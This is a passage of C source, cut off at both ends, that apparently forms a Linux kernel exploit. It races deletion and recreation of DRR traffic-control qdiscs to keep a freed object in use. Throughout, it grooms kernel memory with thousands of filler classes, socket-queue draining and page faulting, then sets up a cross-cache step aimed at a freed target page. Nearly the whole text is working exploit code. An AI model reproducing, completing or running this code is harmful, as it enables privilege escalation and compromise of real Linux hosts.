		pthread_cond_wait(&w->gate->cond, &w->gate->mutex);
	abort = w->gate->abort;
	pthread_mutex_unlock(&w->gate->mutex);
	if (abort)
		return NULL;
	/* Submit a unique drrpinXX filter request on Z's handle. */
	request_tc(&r, RTM_NEWTFILTER, NLM_F_CREATE | NLM_F_EXCL,
		   w->index, 0, Z_HANDLE);
	r.u.tc.tcm_info = ((100U + w->number) << 16) | htons(ETH_P_ALL);
	snprintf(kind, sizeof(kind), "drrpin%02u", w->number);
	add_string(&r, TCA_KIND, kind);
	/* Mark the worker started while its netlink request is in flight. */
	__atomic_store_n(&w->started, 1, __ATOMIC_RELEASE);
	(void)transact(&w->route, &r);
	return NULL;
}

static int join_workers(struct worker *workers, unsigned int count,
			unsigned int timeout_s)
{
	struct timespec deadline;
	unsigned int errors = 0;

	/* Join workers against one shared timeout and close their sockets. */
	clock_gettime(CLOCK_REALTIME, &deadline);
	deadline.tv_sec += timeout_s;
	for (unsigned int i = 0; i < count; ++i) {
		int error = pthread_timedjoin_np(workers[i].thread, NULL,
						 &deadline);

		if (error) {
			errors++;
			continue;
		}
		close(workers[i].route.fd);
		workers[i].route.fd = -1;
	}
	return errors ? -1 : 0;
}

static void build_frame(unsigned char frame[64],
			const unsigned char dst[ETH_ALEN],
			const unsigned char src[ETH_ALEN],
			unsigned int seed)
{
	/* Build a minimal non-IP Ethernet frame with a test pattern. */
	memset(frame, 0, 64);
	memcpy(frame, dst, ETH_ALEN);
	memcpy(frame + ETH_ALEN, src, ETH_ALEN);
	frame[12] = 0x88;
	frame[13] = 0xb5;
	for (int i = 14; i < 64; ++i)
		frame[i] = (unsigned char)(i * 37 + seed);
}

static void cleanup_retention_state(struct route *nl, int index)
{
	/* Remove stale X qdiscs from both TX queues. */
	del_qdisc_parent_quiet(nl, index, MQ_CLASS_TXQ1, X_HANDLE);
	del_qdisc_parent_quiet(nl, index, MQ_CLASS_TXQ0, X_HANDLE);
}

/* Phase 1: keep Z alive across X teardown and rebind it under X'. */
int retention_attempt(struct route *nl, int index,
		      unsigned int attempt, unsigned int lead_us)
{
	struct gate gate = {
		.mutex = PTHREAD_MUTEX_INITIALIZER,
		.cond = PTHREAD_COND_INITIALIZER,
	};
	struct worker workers[MAX_WORKERS];
	unsigned int opened = 0, started = 0;
	bool gate_released = false;
	char label[32];
	int rc = 0;

	/* Prefix netlink failure labels with the current attempt. */
	snprintf(label, sizeof(label), "[try%u] ", attempt);

	/* Prepare pinning workers on CPU0, then run netlink teardown on CPU1. */
	pin_cpu(cpu_for_role(0));
	cleanup_retention_state(nl, index);

	/* Spawn workers, each with its own netlink socket. */
	memset(workers, 0, sizeof(workers));
	for (unsigned int i = 0; i < opt.workers; ++i) {
		int err;

		workers[i].gate = &gate;
		workers[i].number = i;
		workers[i].index = index;
		workers[i].route.fd = -1;
		if (route_open(&workers[i].route)) {
			break;
		}
		opened++;
		err = pthread_create(&workers[i].thread, NULL,
				     filter_worker, &workers[i]);
		if (err) {
			break;
		}
		started++;
	}
	/* Abort and clean up if worker setup failed partially. */
	if (started != opt.workers) {
		release_gate(&gate, true);
		join_workers(workers, started, 10);
		for (unsigned int i = started; i < opened; ++i)
			close(workers[i].route.fd);
		return -1;
	}

	/* Create X on TXQ1 with Z as a child qdisc and class. */
	pin_cpu(cpu_for_role(1));
	if (create_drr_qdisc(nl, index, MQ_CLASS_TXQ1, X_HANDLE, label))
		goto fail_init;
	if (create_drr_class(nl, index, X_HANDLE, X_CLASS,
			     NLM_F_CREATE | NLM_F_EXCL, label, true))
		goto fail_init;
	if (create_drr_qdisc(nl, index, X_CLASS, Z_HANDLE, label))
		goto fail_init;
	if (create_drr_class(nl, index, Z_HANDLE, Z_CLASS,
			     NLM_F_CREATE | NLM_F_EXCL, label, true))
		goto fail_init;

	/* Let workers enter request_module() and pin Z. */
	release_gate(&gate, false);
	gate_released = true;

	{
		/* Wait until every worker has marked itself started. */
		uint64_t deadline = now_us() + 5000000ULL;
		unsigned int ready;

		while (now_us() < deadline) {
			ready = 0;
			for (unsigned int i = 0; i < started; ++i)
				ready += __atomic_load_n(&workers[i].started,
							 __ATOMIC_ACQUIRE) != 0;
			if (ready == started)
				break;
			sched_yield();
		}
	}
	/* Optional offset used to sweep the release timing on retries. */
	if (lead_us)
		usleep(lead_us);

	/* Free X on TXQ1 while workers hold Z alive. */
	if (del_qdisc_parent_quiet(nl, index, MQ_CLASS_TXQ1, X_HANDLE)) {
		goto out;
	}

	/* Recreate same-handle X' on TXQ0. */
	if (create_drr_qdisc(nl, index, MQ_CLASS_TXQ0, X_HANDLE, label))
		goto out;
	if (create_drr_class(nl, index, X_HANDLE, X_CLASS,
			     NLM_F_CREATE | NLM_F_EXCL, label, true))
		goto out;

	/* Relink retained Z under X' class 2:1 without changing its TXQ. */
	if (link_drr_qdisc_replace(nl, index, X_CLASS, Z_HANDLE, label))
		goto out;
	rc = 1;
out:
	/* Join pinning workers and clean up state on failed attempts. */
	pin_cpu(cpu_for_role(0));
	if (gate_released)
		join_workers(workers, started, 60);
	else {
		release_gate(&gate, true);
		join_workers(workers, started, 10);
	}
	if (!rc)
		cleanup_retention_state(nl, index);
	return rc;
fail_init:
	rc = 0;
	goto out;
}

static int build_gso_frame(const unsigned char dst[ETH_ALEN],
			   const unsigned char src[ETH_ALEN],
			   unsigned int payload_len, unsigned int gso_size,
			   unsigned char **out_buf, size_t *out_len)
{
	struct virtio_net_hdr *vh;
	struct iphdr *iph;
	struct tcphdr *th;
	size_t frame_len = 14 + 20 + 20 + payload_len;
	unsigned char *buf = calloc(1, sizeof(*vh) + frame_len);

	if (!buf)
		return -1;
	/* Fill Ethernet, IPv4 TCP headers and GSO payload. */
	vh = (struct virtio_net_hdr *)buf;
	memcpy(buf + sizeof(*vh), dst, ETH_ALEN);
	memcpy(buf + sizeof(*vh) + ETH_ALEN, src, ETH_ALEN);
	buf[sizeof(*vh) + 12] = 0x08;
	buf[sizeof(*vh) + 13] = 0x00;
	iph = (struct iphdr *)(buf + sizeof(*vh) + 14);
	iph->version = 4;
	iph->ihl = 5;
	iph->tot_len = (frame_len - 14 <= 65535) ?
		htons((uint16_t)(frame_len - 14)) : 0;
	iph->ttl = 64;
	iph->protocol = IPPROTO_TCP;
	iph->saddr = htonl(0x0a000001U);
	iph->daddr = htonl(0x0a090909U);
	iph->check = ip_checksum(iph, sizeof(*iph));
	th = (struct tcphdr *)((unsigned char *)iph + 20);
	th->source = htons(12345);
	th->dest = htons(80);
	th->seq = htonl(1);
	th->doff = 5;
	th->ack = 1;
	th->psh = 1;
	th->window = htons(65535);
	memset((unsigned char *)th + 20, 0x41, payload_len);
	/* Describe TCPv4 GSO/checksum offload to AF_PACKET. */
	vh->flags = VIRTIO_NET_HDR_F_NEEDS_CSUM;
	vh->gso_type = VIRTIO_NET_HDR_GSO_TCPV4;
	vh->hdr_len = 54;
	vh->gso_size = (uint16_t)gso_size;
	vh->csum_start = 34;
	vh->csum_offset = 16;
	*out_buf = buf;
	*out_len = sizeof(*vh) + frame_len;
	return 0;
}

static void *x_runner(void *arg)
{
	struct xctx *x = arg;
	struct msghdr msg;
	struct iovec iov;
	unsigned char *buf = NULL;
	size_t len = 0;
	int fd;

	/* Long GSO send defines t_runner_enter and keeps the path busy. */
	pin_cpu(cpu_for_role(2));
	/* Open raw socket and build the long GSO frame. */
	fd = open_raw_pkt_proto(x->index, (int)opt.x_gso_prio, 1, ETH_P_IP);
	if (fd < 0) {
		__atomic_store_n(&x->runner_ready, 1, __ATOMIC_RELEASE);
		return NULL;
	}
	if (build_gso_frame(x->dst, x->src, opt.x_gso_payload,
			    opt.x_gso_size, &buf, &len)) {
		close(fd);
		__atomic_store_n(&x->runner_ready, 1, __ATOMIC_RELEASE);
		return NULL;
	}
	/* Prepare the single-buffer send message. */
	memset(&msg, 0, sizeof(msg));
	iov.iov_base = buf;
	iov.iov_len = len;
	msg.msg_iov = &iov;
	msg.msg_iovlen = 1;

	/* Signal readiness, wait for release, and stamp the send entry/exit. */
	__atomic_store_n(&x->runner_ready, 1, __ATOMIC_RELEASE);
	while (!__atomic_load_n(&x->runner_go, __ATOMIC_ACQUIRE))
		sched_yield();
	x->t_runner_enter = now_us();
	__atomic_store_n(&x->runner_entered, 1, __ATOMIC_RELEASE);
	(void)sendmsg(fd, &msg, MSG_DONTWAIT);
	x->t_runner_end = now_us();
	close(fd);
	free(buf);
	return NULL;
}

static void *x_target(void *arg)
{
	struct xctx *x = arg;
	unsigned char frame[64];
	int fds[8];

	/* Target flood starts shortly after the delete batch begins. */
	pin_cpu(cpu_for_role(3));
	/* Open several Z-class sockets to spread the small-packet flood. */
	for (int i = 0; i < 8; i++)
		fds[i] = open_raw_pkt_proto(x->index, (int)Z_CLASS, 0, ETH_P_IP);
	build_frame(frame, x->dst, x->src, 0x1234);
	__atomic_store_n(&x->target_ready, 1, __ATOMIC_RELEASE);
	/* Synchronize with the runner, then delay until the target window. */
	while (!__atomic_load_n(&x->runner_entered, __ATOMIC_ACQUIRE))
		sched_yield();
	wait_until_us(x->t_runner_enter + opt.x_target_start_us);
	x->t_target_start = now_us();
	{
		struct mmsghdr msgs[32];
		struct iovec iovs[32];
		unsigned int rot = 0;

		/* Prebuild 32 identical messages for batched sends. */
		for (int k = 0; k < 32; k++) {
			memset(&msgs[k], 0, sizeof(msgs[k]));
			iovs[k].iov_base = frame;
			iovs[k].iov_len = sizeof(frame);
			msgs[k].msg_hdr.msg_iov = &iovs[k];
			msgs[k].msg_hdr.msg_iovlen = 1;
		}
		/* Flood until the requested count or until the delete phase ends. */
		while (x->target_sent < opt.x_target_count) {
			int fdidx = (int)(rot++ % 8);
			int n;
			if (fds[fdidx] < 0)
				continue;
			if (__atomic_load_n(&x->stop, __ATOMIC_RELAXED))
				break;
			n = sendmmsg(fds[fdidx], msgs, 32, MSG_DONTWAIT);
			if (n > 0) {
				x->target_sent += (unsigned int)n;
				scaled_sleep_us(80);
			} else {
				x->target_err++;
				sched_yield();
			}
		}
	}
	/* Record window end and close flood sockets. */
	x->t_target_end = now_us();
	for (int i = 0; i < 8; i++)
		if (fds[i] >= 0)
			close(fds[i]);
	return NULL;
}

static int recv_acks(struct route *nl, uint32_t seq1, uint32_t seq2,
		     int *ret1, int *ret2)
{
	bool got2 = false;
	int tries = 0;

	/* Collect acks for the batched delete/create exchange. */
	*ret1 = 0;
	*ret2 = -2;
	while (!got2 && tries++ < 8) {
		union {
			struct nlmsghdr align;
			unsigned char bytes[65536];
		} buf;
		ssize_t count = receive(nl, buf.bytes, sizeof(buf.bytes));
		int remaining;
		char ext[256];

		if (count < 0)
			return -1;
		/* Scan every NLMSG_ERROR in the received datagram. */
		remaining = (int)count;
		for (struct nlmsghdr *h = (struct nlmsghdr *)buf.bytes;
		     NLMSG_OK(h, remaining); h = NLMSG_NEXT(h, remaining)) {
			if (h->nlmsg_type != NLMSG_ERROR)
				continue;
			if (h->nlmsg_seq == seq1) {
				*ret1 = parse_ack(h, ext, sizeof(ext));
			} else if (h->nlmsg_seq == seq2) {
				*ret2 = parse_ack(h, ext, sizeof(ext));
				got2 = true;
			}
		}
	}
	return got2 ? 0 : -1;
}

static int delete_and_create_batched(struct route *nl, int del_index,
				     uint32_t del_qdisc, uint32_t del_class,
				     int new_index, uint32_t new_qdisc,
				     uint32_t new_class, uint32_t quantum,
				     int *del_ret, int *create_ret)
{
	struct request del, tmp;
	struct rtattr *options;
	struct sockaddr_nl kernel = { .nl_family = AF_NETLINK };
	unsigned char *buf;
	size_t cap = 65536, total = 0, mlen;
	uint32_t seq_last;
	ssize_t sent;

	/* Allocate one buffer for the delete+create datagram. */
	buf = calloc(1, cap);
	if (!buf)
		return -1;
	/* Append the delete first without requesting an ACK. */
	request_tc(&del, RTM_DELTCLASS, 0, del_index, del_class, del_qdisc);
	del.n.nlmsg_flags &= ~NLM_F_ACK;
	del.n.nlmsg_seq = ++nl->seq;
	memcpy(buf, &del, del.n.nlmsg_len);
	total = NLMSG_ALIGN(del.n.nlmsg_len);

	/* Append the new drr class with its quantum option. */
	request_tc(&tmp, RTM_NEWTCLASS, NLM_F_CREATE | NLM_F_EXCL,
		   new_index, new_class, new_qdisc);
	add_string(&tmp, TCA_KIND, "drr");
	options = nest_start(&tmp, TCA_OPTIONS);
	add_attr(&tmp, TCA_DRR_QUANTUM, &quantum, sizeof(quantum));
	end_nest(&tmp, options);
	tmp.n.nlmsg_seq = ++nl->seq;
	seq_last = tmp.n.nlmsg_seq;
	mlen = NLMSG_ALIGN(tmp.n.nlmsg_len);
	/* Bounds-check and append the create message. */
	if (total + mlen > cap) {
		free(buf);
		errno = EMSGSIZE;
		return -1;
	}
	memcpy(buf + total, &tmp, tmp.n.nlmsg_len);
	total += mlen;
	/* Send both operations together so RTNL handles them in one batch. */
	*del_ret = 0;
	*create_ret = -1;
	do {
		sent = sendto(nl->fd, buf, total, 0,
			      (struct sockaddr *)&kernel, sizeof(kernel));
	} while (sent < 0 && errno == EINTR);
	free(buf);
	if (sent < 0)
		return -1;
	if ((size_t)sent != total) {
		errno = EIO;
		return -1;
	}
	return recv_acks(nl, 0, seq_last, del_ret, create_ret);
}

static void *x_delete(void *arg)
{
	struct xctx *x = arg;
	struct route nl;
	int dr = -1, cr = -1;

	/* Open a dedicated route socket for the delete thread. */
	if (route_open(&nl)) {
		x->del_ret = -errno;
		x->create_ret = -errno;
		return NULL;
	}

	/* Pin on CPU1, announce readiness, and wait for the runner window. */
	pin_cpu(cpu_for_role(1));
	__atomic_store_n(&x->del_ready, 1, __ATOMIC_RELEASE);
	while (!__atomic_load_n(&x->runner_entered, __ATOMIC_ACQUIRE))
		sched_yield();
	wait_until_us(x->t_runner_enter + opt.x_delete_start_us);
	x->t_del_start = now_us();
	/* Delete Z and recreate its class under W as one RTNL batch. */
	(void)delete_and_create_batched(&nl, x->index, Z_HANDLE, Z_CLASS,
					x->w_index, W_HANDLE, W_CLASS,
					1U << 20, &dr, &cr);
	/* Record completion times and tell the target flood to stop. */
	x->t_del_ret = now_us();
	x->del_ret = dr;
	x->create_ret = cr;
	x->t_create_end = now_us();
	__atomic_store_n(&x->stop, 1, __ATOMIC_RELEASE);
	close(nl.fd);
	return NULL;
}

static void *w_gso_runner(void *arg)
{
	struct wg_run *g = arg;
	unsigned char *buf = NULL;
	size_t len = 0;
	struct iovec iov;
	struct msghdr msg;
	int fds[8];
	const int nfds = (int)(sizeof(fds) / sizeof(fds[0]));

	/* Pin the runner and build the slow W guard GSO frame. */
	pin_cpu(g->cpu);
	for (int i = 0; i < nfds; i++)
		fds[i] = -1;
	if (build_gso_frame(g->dst, g->src, g->payload, g->gso_size,
			    &buf, &len)) {
		__atomic_store_n(&g->ready, 1, __ATOMIC_RELEASE);
		return NULL;
	}
	/* Open several guard-class GSO sockets with large send buffers. */
	for (int i = 0; i < nfds; i++) {
		fds[i] = open_raw_pkt_proto(g->index, g->priority, 1,
					     ETH_P_IP);
		if (fds[i] >= 0) {
			int sb = 8 * 1024 * 1024;
			setsockopt(fds[i], SOL_SOCKET, SO_SNDBUF, &sb,
				   sizeof(sb));
		}
		if (fds[i] < 0) {
			for (int j = 0; j < i; j++)
				close(fds[j]);
			free(buf);
			__atomic_store_n(&g->ready, 1, __ATOMIC_RELEASE);
			return NULL;
		}
	}
	/* Prepare send message, then wait for the release flag. */
	memset(&msg, 0, sizeof(msg));
	iov.iov_base = buf;
	iov.iov_len = len;
	msg.msg_iov = &iov;
	msg.msg_iovlen = 1;
	__atomic_store_n(&g->ready, 1, __ATOMIC_RELEASE);
	while (!__atomic_load_n(&g->go, __ATOMIC_ACQUIRE))
		sched_yield();
	__atomic_store_n(&g->entered, 1, __ATOMIC_RELEASE);
	/* Send the requested number of frames, rotating sockets and backing off. */
	{
		unsigned int rot = 0, done_iters = 0;
		bool eagain_cycle = false;

		while (done_iters < g->count) {
			ssize_t n;
			int fd = fds[rot++ % (unsigned int)nfds];

			do {
				n = sendmsg(fd, &msg, MSG_DONTWAIT);
			} while (n < 0 && errno == EINTR);
			if (n > 0) {
				done_iters++;
				eagain_cycle = false;
			} else {
				if (n < 0 && (errno == EAGAIN || errno == ENOBUFS)) {
					if (++g->errors > 20000) {
						done_iters++;
					} else if (!eagain_cycle) {
						eagain_cycle = true;
						scaled_sleep_us(50);
					}
				} else {
					g->errors++;
					done_iters++;
				}
			}
		}
	}
	/* Release sockets and frame buffer. */
	for (int i = 0; i < nfds; i++)
		close(fds[i]);
	free(buf);
	return NULL;
}

static void *frag_sender(void *arg)
{
	struct frag_ctx *f = arg;
	struct sockaddr_in src = {0}, dst = {0};
	int udps[4] = {-1, -1, -1, -1};
	int mp[2] = {-1, -1};
	unsigned char *linbuf = NULL;

	/* Pin and enter the sender-side netns. */
	pin_cpu(f->cpu);
	if (setns(f->fd_ns1, CLONE_NEWNET))
		return NULL;
	src.sin_family = AF_INET;
	src.sin_addr.s_addr = htonl(0x0a000001U);
	dst.sin_family = AF_INET;
	dst.sin_port = htons(5555);
	dst.sin_addr.s_addr = htonl(0x0a010002U);
	/* Create four connected UDP sockets with large send buffers. */
	for (int u = 0; u < 4; u++) {
		int udp = socket(AF_INET, SOCK_DGRAM | SOCK_CLOEXEC, 0);
		if (udp < 0) {
			__atomic_store_n(&f->ready, 1, __ATOMIC_RELEASE);
			return NULL;
		}
		{
			int sb = 8 * 1024 * 1024;
			setsockopt(udp, SOL_SOCKET, SO_SNDBUF, &sb, sizeof(sb));
		}
		src.sin_port = 0;
		if (bind(udp, (struct sockaddr *)&src, sizeof(src)) ||
		    connect(udp, (struct sockaddr *)&dst, sizeof(dst))) {
			close(udp);
			__atomic_store_n(&f->ready, 1, __ATOMIC_RELEASE);
			return NULL;
		}
		udps[u] = udp;
	}
	/* Scratch pipe carries the spliced target/padding pages per packet. */
	if (pipe2(mp, O_CLOEXEC)) {
		__atomic_store_n(&f->ready, 1, __ATOMIC_RELEASE);
		return NULL;
	}
	__atomic_store_n(&f->ready, 1, __ATOMIC_RELEASE);
	while (!__atomic_load_n(&f->go, __ATOMIC_ACQUIRE))
		scaled_sleep_us(50);
	/* Allocate the linear UDP header/body prefix. */
	if (f->linear_len > 0) {
		linbuf = malloc((size_t)f->linear_len);
		if (!linbuf) {
			__atomic_store_n(&f->done, 1, __ATOMIC_RELEASE);
			return NULL;
		}
		memset(linbuf, 0x5c, (size_t)f->linear_len);
	}
	/* Build each fragmented UDP datagram from one target page. */
	for (unsigned int i = 0; i < f->count; i++) {
		ssize_t n;
		bool bad = false;
		size_t total;

		/* Attach the target pipe page and the padding page via tee. */
		n = tee(f->tp_r[i], mp[1], 8, 0);
		if (n != 8) {
			f->errors++;
			bad = true;
		}
		if (!bad && f->pad_r >= 0) {
			n = tee(f->pad_r, mp[1], (size_t)f->pad_len, 0);
			if (n != (ssize_t)f->pad_len) {
				f->errors++;
				bad = true;
			}
		}
		if (bad)
			continue;
		total = 8 + (f->pad_r >= 0 ? (size_t)f->pad_len : 0);
		/* Send the linear part with MSG_MORE, then splice pages as payload. */
		{
			int udp = udps[i & 3];
			if (linbuf) {
				ssize_t lr;
				for (;;) {
					lr = send(udp, linbuf,
						  (size_t)f->linear_len,
						  MSG_MORE | MSG_DONTWAIT);
					if (lr == (ssize_t)f->linear_len)
						break;
					if (lr < 0 && (errno == EAGAIN ||
						       errno == EWOULDBLOCK)) {
						scaled_sleep_us(50);
						continue;
					}
					f->errors++;
					bad = true;
					break;
				}
			}
			if (bad)
				continue;
			for (;;) {
				n = splice(mp[0], NULL, udp, NULL, total,
					    SPLICE_F_NONBLOCK);
				if (n > 0 || (n < 0 && errno != EAGAIN &&
					      errno != EWOULDBLOCK))
					break;
				scaled_sleep_us(50);
			}
			if (n == (ssize_t)total)
				f->sent++;
			else
				f->errors++;
		}
	}
	/* Signal completion and release per-thread resources. */
	__atomic_store_n(&f->done, 1, __ATOMIC_RELEASE);
	for (int u = 0; u < 4; u++)
		if (udps[u] >= 0)
			close(udps[u]);
	close(mp[0]);
	close(mp[1]);
	free(linbuf);
	return NULL;
}

static void *x_trigger_thread(void *arg)
{
	struct trig_ctx *t = arg;
	struct mmsghdr msgs[32];
	struct iovec iovs[32];
	unsigned char frame[64];
	uint64_t tend;
	int fd;

	/* Pin on CPU1 and prepare raw Z-class trigger frames. */
	pin_cpu(cpu_for_role(1));
	fd = open_raw_pkt_proto(t->index, (int)Z_CLASS, 0, ETH_P_IP);
	build_frame(frame, t->dst, t->src, 0x5555);
	for (int k = 0; k < 32; k++) {
		memset(&msgs[k], 0, sizeof(msgs[k]));
		iovs[k].iov_base = frame;
		iovs[k].iov_len = sizeof(frame);
		msgs[k].msg_hdr.msg_iov = &iovs[k];
		msgs[k].msg_hdr.msg_iovlen = 1;
	}
	/* Busy-wait for the tail watcher to arm the trigger. */
	__atomic_store_n(&t->ready, 1, __ATOMIC_RELEASE);
	while (!__atomic_load_n(&t->go, __ATOMIC_ACQUIRE))
		__asm__ __volatile__("pause" ::: "memory");
	/* Send paced Z packets until the duration or packet cap. */
	tend = now_us() + t->duration_us;
	while (now_us() < tend &&
	       (!t->max_packets || t->sent < t->max_packets)) {
		int n = sendmmsg(fd, msgs, 1, MSG_DONTWAIT);
		if (n > 0) {
			t->sent += (unsigned int)n;
			if (t->gap_us)
				scaled_sleep_us(t->gap_us);
		} else {
			t->errs++;
		}
	}
	if (fd >= 0)
		close(fd);
	return NULL;
}

static void *tail_watch_thread(void *arg)
{
	struct tail_watch *t = arg;
	struct qstats cq, gq;
	uint64_t end;
	struct route nl;
	int guard_gone = 0;

	/* Pin on CPU2 and open a netlink socket for queue stats. */
	pin_cpu(cpu_for_role(2));
	memset(&nl, 0, sizeof(nl));
	nl.fd = -1;
	if (route_open(&nl)) {
		__atomic_store_n(&t->ready, 1, __ATOMIC_RELEASE);
		return NULL;
	}
	__atomic_store_n(&t->ready, 1, __ATOMIC_RELEASE);
	end = now_us() + 7000000ULL;
	/* Watch guard class drain first, then watch W class cross the trigger depth. */
	while (now_us() < end && !__atomic_load_n(t->go, __ATOMIC_ACQUIRE)) {
		if (!guard_gone) {
			if (read_tclass_stats(&nl, t->w_index, W_HANDLE,
					      W_GUARD_CLASS, &gq) == 0 &&
			    gq.have && gq.qlen == 0) {
				guard_gone = 1;
				if (read_tclass_stats(&nl, t->w_index,
						      W_HANDLE, W_CLASS,
						      &cq) == 0 && cq.have &&
				    cq.qlen <= t->trig_qlen) {
					__atomic_store_n(t->go, 1, __ATOMIC_RELEASE);
					break;
				}
			}
			continue;
		}
		if (read_tclass_stats(&nl, t->w_index, W_HANDLE,
				      W_CLASS, &cq) == 0 && cq.have) {
			if (cq.qlen <= t->trig_qlen) {
				__atomic_store_n(t->go, 1, __ATOMIC_RELEASE);
				break;
			}
			if (cq.qlen == 0)
				break;
		}
	}
	/* Stop watching once triggered or timed out. */
	close(nl.fd);
	return NULL;
}

static void *predrain_thread(void *arg)
{
	struct pre_ctx *p = arg;
	/* Pin and fault this CPU's slice of predrain pages for the wave. */
	pin_cpu(p->cpu);
	for (int k = 0; k < p->npages; k++) {
		uintptr_t a = p->base + (((uint64_t)p->wave * 64 + k) << 30);
		*(volatile uint8_t *)a = 0x5a;
	}
	return NULL;
}

static void drain_skb_barn(int port_base, int nrx, int per)
{
	int btx = socket(AF_INET, SOCK_DGRAM | SOCK_CLOEXEC, 0);
	unsigned char bb[64] = {0};

	/* Clamp receiver/socket counts to safe bounds. */
	if (nrx < 1)
		nrx = 1;
	if (nrx > 32)
		nrx = 32;
	if (per < 1)
		per = 1;

	if (btx < 0)
		return;
	/* Fill loopback receiver queues to drain skb sheaves before the race. */
	for (int hi = 0; hi < nrx; hi++) {
		int rfd = socket(AF_INET, SOCK_DGRAM | SOCK_CLOEXEC, 0);
		int rb = 1024 * 1024;
		struct sockaddr_in a = {0};

		if (rfd < 0)
			continue;
		setsockopt(rfd, SOL_SOCKET, SO_RCVBUF, &rb, sizeof(rb));
		a.sin_family = AF_INET;
		a.sin_addr.s_addr = htonl(0x7f000001U);
		a.sin_port = htons((uint16_t)(port_base + hi));
		if (bind(rfd, (struct sockaddr *)&a, sizeof(a)))
			continue;
		for (int k = 0; k < per; k++) {
			ssize_t r = sendto(btx, bb, sizeof(bb), MSG_DONTWAIT,
					   (struct sockaddr *)&a, sizeof(a));
			if (r != (ssize_t)sizeof(bb))
				break;
		}
	}
}

int cc_to_dirty(struct route *nl, int index, int peer_index,
			  const unsigned char tx_mac[ETH_ALEN],
			  const unsigned char rx_mac[ETH_ALEN])
{
	struct xctx x;
	pthread_t tr, tt, td;
	uint64_t wait_deadline;

	/* Shared timing context for the runner, target flood and delete threads. */
	log_step("race: preparing trigger resources");
	memset(&x, 0, sizeof(x));
	x.index = index;
	memcpy(x.dst, rx_mac, ETH_ALEN);
	memcpy(x.src, tx_mac, ETH_ALEN);

	/* Check pipe must exist before the target page is freed. */
	if (g_chk_fd[0] < 0 && pipe2(g_chk_fd, O_CLOEXEC)) {
		return -1;
	}
	pin_cpu(cpu_for_role(0));
	link_up(nl, peer_index, "keep dnrrx up");

	/* Build the nested drr class table used during the cross-TXQ race. */
	if (create_drr_qdisc(nl, index, Z_CLASS, NEST_HANDLE,
			     "create nested drr5 under Z class 3:1"))
		return -1;
	if (create_drr_class_q(nl, index, NEST_HANDLE, NEST_CLASS,
			       NLM_F_CREATE | NLM_F_EXCL, 1U << 20,
			       "create nested target class 5:target", true))
		return -1;
	if (add_matchall_classid(nl, index, NEST_HANDLE, NEST_CLASS, 1,
				 "nested class 5:target"))
		return -1;
	/* Populate filler classes to shape the drr class cache/slab. */
	for (unsigned int i = 1; i <= 15000; i++) {
		uint32_t cid = NEST_HANDLE | (i & 0xffff);

		if (cid == NEST_CLASS)
			continue;
		(void)create_drr_class_q(nl, index, NEST_HANDLE, cid,
					 NLM_F_CREATE | NLM_F_EXCL,
					 1500, NULL, false);
	}

	/* Create guard classes and steer X' traffic to class 2:1. */
	if (create_drr_class_q(nl, index, Z_HANDLE, Z_GUARD_CLASS,
			       NLM_F_CREATE | NLM_F_EXCL, 1U << 20,
			       "create Z class 3:2", true))
		return -1;
	if (create_drr_class_q(nl, index, X_HANDLE, X_GUARD_CLASS,
			       NLM_F_CREATE | NLM_F_EXCL, 0xffffffffU,
			       "create X' guard class 2:2", true))
		return -1;
	if (create_drr_class_q(nl, index, X_HANDLE, X_CLASS, 0, 1U << 20,
			       "update X' class 2:1 quantum", true))
		return -1;
	if (add_matchall_classid(nl, index, X_HANDLE, X_CLASS, 1,
				 "X' class 2:1"))
		return -1;

	/* Negative size-table overhead widens the effective drain window. */
	if (change_qdisc_stab(nl, index, MQ_CLASS_TXQ0, X_HANDLE,
			      -64000, "set X' negative stab overhead"))
		return -1;

	/* Create and configure the second veth pair W used for the guard queue. */
	if (create_veth_pair(nl, W_TX, W_RX, 1))
		return -1;
	{
		int wi = (int)if_nametoindex(W_TX);
		int wpi = (int)if_nametoindex(W_RX);
		if (!wi || !wpi)
			fatal("network setup failed");
		x.w_index = wi;
		if (link_up(nl, wi, "bring wtxtx up") ||
		    link_up(nl, wpi, "bring wtxrx up"))
			return -1;
		if (set_link_txqlen(nl, wi, 16384, "set wtxtx txqlen 16384"))
			return -1;
		if (get_mac(W_RX, x.w_dst) || get_mac(W_TX, x.w_src))
			return -1;

		/* Let W links settle, then install its root drr qdisc. */
		msleep(2000);
		if (del_root_quiet(nl, wi))
			return -1;

		if (create_drr_qdisc(nl, wi, TC_H_ROOT, W_HANDLE,
				     "create root drr W(4:)"))
			return -1;
	}

	/* Disable hardware TSO so qdisc sees segmentation work. */
	ethtool_set_tso(TX, 0);

	/* Open the X' feed socket and prepare the chained GSO frame. */
	int feed_fd = open_raw_pkt_proto(index, (int)opt.x_gso_prio, 1, ETH_P_IP);
	if (feed_fd >= 0) {
		int sb = 16 * 1024 * 1024, gsb = 0;
		socklen_t sl = sizeof(gsb);
		setsockopt(feed_fd, SOL_SOCKET, SO_SNDBUF, &sb, sizeof(sb));
		getsockopt(feed_fd, SOL_SOCKET, SO_SNDBUF, &gsb, &sl);
	}
	struct virtio_net_hdr *feed_vh = NULL;
	struct msghdr feed_msg;
	struct iovec feed_iov;
	size_t feed_frame_len = 14 + 20 + 20 + opt.x_chain_payload;
	if (feed_fd < 0) {
		return -1;
	}
	/* Build the large GSO frame sent on the X' guard class. */
	{
		struct iphdr *iph;
		struct tcphdr *th;
		unsigned char *b = calloc(1, sizeof(*feed_vh) + feed_frame_len);
		if (!b) {
			close(feed_fd);
			return -1;
		}
		feed_vh = (struct virtio_net_hdr *)b;
		memcpy(b + sizeof(*feed_vh), rx_mac, ETH_ALEN);
		memcpy(b + sizeof(*feed_vh) + ETH_ALEN, tx_mac, ETH_ALEN);
		b[sizeof(*feed_vh) + 12] = 0x08;
		b[sizeof(*feed_vh) + 13] = 0x00;
		iph = (struct iphdr *)(b + sizeof(*feed_vh) + 14);
		iph->version = 4;
		iph->ihl = 5;
		iph->tot_len = (feed_frame_len - 14 <= 65535) ?
			htons((uint16_t)(feed_frame_len - 14)) : 0;
		iph->ttl = 64;
		iph->protocol = IPPROTO_TCP;
		iph->saddr = htonl(0x0a000001U);
		iph->daddr = htonl(0x0a090909U);
		iph->check = ip_checksum(iph, sizeof(*iph));
		th = (struct tcphdr *)((unsigned char *)iph + 20);
		th->source = htons(12345);
		th->dest = htons(80);
		th->seq = htonl(1);
		th->doff = 5;
		th->ack = 1;
		th->psh = 1;
		th->window = htons(65535);
		memset((unsigned char *)th + 20, 0x42, opt.x_chain_payload);
		feed_vh->flags = VIRTIO_NET_HDR_F_NEEDS_CSUM;
		feed_vh->gso_type = VIRTIO_NET_HDR_GSO_TCPV4;
		feed_vh->hdr_len = 54;
